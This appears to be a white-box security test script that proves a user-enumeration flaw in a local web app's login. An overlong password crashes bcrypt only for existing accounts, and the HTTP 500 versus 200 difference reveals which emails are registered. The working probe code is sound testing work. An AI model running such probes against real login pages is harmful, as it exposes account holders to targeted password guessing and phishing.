"""
White-box test 04 - User-enumeration oracle via the bcrypt overlong-password crash.

In /login (app.py) the flow is:
    user = SELECT ... WHERE email = ?
    if user:
        if locked: return lock message
        if bcrypt.checkpw(password, hash):   # <-- raises ValueError if >72 bytes
            ...
So an overlong (>72 byte) password produces:
    * HTTP 500  when the email EXISTS (checkpw is reached and raises)
    * HTTP 200 generic error  when the email does NOT exist (checkpw never runs)
That status difference leaks whether an account exists, defeating the generic
"email or password is incorrect" message.

The ValueError fires BEFORE the failed-attempt counter/lockout update, so this
probe does not lock or otherwise mutate the target account.

Tests one known-existing email and one random non-existing email.
No .env/DB/Mailpit; CSRF token obtained legitimately from the login page.
"""
import re
import sys
import urllib.request
import urllib.error
import urllib.parse
import http.cookiejar

BASE = "http://127.0.0.1:5000"


def probe(email, password):
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    with opener.open(BASE + "/login") as resp:
        html = resp.read().decode("utf-8", "replace")
    csrf = re.search(r'name="csrf_token"[^>]*value="([^"]+)"', html).group(1)
    data = urllib.parse.urlencode({
        "csrf_token": csrf, "email": email, "password": password,
    }).encode()
    req = urllib.request.Request(BASE + "/login", data=data, method="POST")
    try:
        with opener.open(req) as resp:
            return resp.status
    except urllib.error.HTTPError as e:
        return e.code


def main():
    existing = sys.argv[1] if len(sys.argv) > 1 else "ov@e.com"
    missing = "definitely-not-a-user-" + "zzz@example.test"
    longpw = "A" * 100
    r_exist = probe(existing, longpw)
    r_missing = probe(missing, longpw)
    print(f"overlong-pw login, EXISTING  email ({existing}): HTTP {r_exist}")
    print(f"overlong-pw login, MISSING   email ({missing}): HTTP {r_missing}")
    print("-" * 70)
    if r_exist == 500 and r_missing != 500:
        print("RESULT: ENUMERATION ORACLE CONFIRMED (500 = exists, "
              f"{r_missing} = does not exist)")
    else:
        print("RESULT: no clear status-difference oracle observed")


if __name__ == "__main__":
    main()
